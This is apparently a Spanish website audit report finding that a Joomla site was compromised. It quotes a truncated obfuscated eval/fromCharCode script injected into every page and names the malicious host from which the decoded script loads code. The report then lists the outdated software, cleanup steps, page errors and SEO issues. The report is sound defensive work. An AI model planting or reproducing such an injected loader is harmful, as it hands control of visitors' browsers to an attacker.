# Informe de la web actual: consultasa.es (2 de diciembre de 2026)

## 1. Seguridad: la web está comprometida (crítico)

En el HTML de **todas las páginas** hay un script inyectado y ofuscado:

```
var so=String;var lit643433=1;eval(so.fromCharCode(102,117,110,99,116,105,111,110, …))
```

Decodificado (sin ejecutarlo), hace una petición `XMLHttpRequest` a
`https://jsapi.whitellllshop.icu/landers/tzt.php` e inserta en la página el JavaScript que devuelva ese
servidor (`/landers/js.js`). Es decir, **un tercero controla qué código se ejecuta en el navegador de
cada visitante**: redirecciones a spam o estafas, falsos avisos de actualización, robo de datos de
formularios, etc. El dominio está construido para parecer legítimo (`whitellllshop`).

Efectos:
- Riesgo para los visitantes y para la reputación de la empresa (Google puede marcar el dominio como
  peligroso y Chrome mostrar una pantalla roja de aviso).
- La petición maliciosa tarda **~21 segundos**: la página se queda «cargando».

Causa probable: software sin actualizar desde 2017.

| Componente | Versión | Estado |
|---|---|---|
| Joomla | 3.7.3 (2017) | Sin soporte desde agosto de 2023; vulnerabilidades públicas |
| PHP | 7.0.33 | Sin soporte desde enero de 2019 |
| Plantilla | wt_factory_free | Gratuita, sin mantenimiento |

### Medidas urgentes (independientes de la nueva web)

1. Poner la web antigua en mantenimiento o desconectarla.
2. Cambiar contraseñas: panel del hosting, FTP/SSH, base de datos, administradores de Joomla y
   cualquier correo cuya contraseña coincida.
3. Revisar en el hosting si hay otros sitios en la misma cuenta (pueden estar infectados también).
4. **No reutilizar ningún archivo del servidor antiguo** en la nueva web: el contenido se ha recuperado
   como texto (`contenido-actual.md`).
5. Comprobar el dominio en Google Search Console → Seguridad.

## 2. Fallos visibles

- Recuadro de error en todas las páginas: «Failed loading XML… Extra content at the end of the
  document» (módulo RSS roto).
- Portada y contacto llenos de titulares de Expansión ajenos a la empresa (constructoras polacas,
  ACS en India…), uno de ellos vacío («Leer»).
- «Servicios», «Valoraciones» y «Consultoría» son categorías vacías: «No hay artículos en esta
  categoría».
- «Actualidad» tiene un solo artículo, de marzo de 2017, que enlaza a un PDF.
- Correo protegido con un script antiguo de Joomla que sale como texto en algunas vistas.
- Errata «Perfil Lindkedin».

## 3. SEO y técnica

- Sin `meta description` en la portada, sin sitemap (`/sitemap.xml` → 404), imágenes sin `alt`.
- URL con `index.php`.
- Cabeceras `no-store, no-cache` en todo: nada se guarda en caché.
- jQuery + jQuery Migrate + Bootstrap 2/3 para una web de 8 páginas.

## 4. Contenido desactualizado

- Valoraciones hipotecarias: citaba RD 685/1982, RD 2486/1998, RD 1393/1990 y RD 1307/1988, hoy
  derogados o sustituidos. En la nueva web se describen los ámbitos de aplicación sin citar esas normas.
- Valoraciones RICS: citaba las «Normas Profesionales de Valoración RICS 2014» y el «International
  Valuation Standards Comitee». Se ha actualizado a «normas profesionales de valoración de RICS» e
  «International Valuation Standards Council (IVSC)».
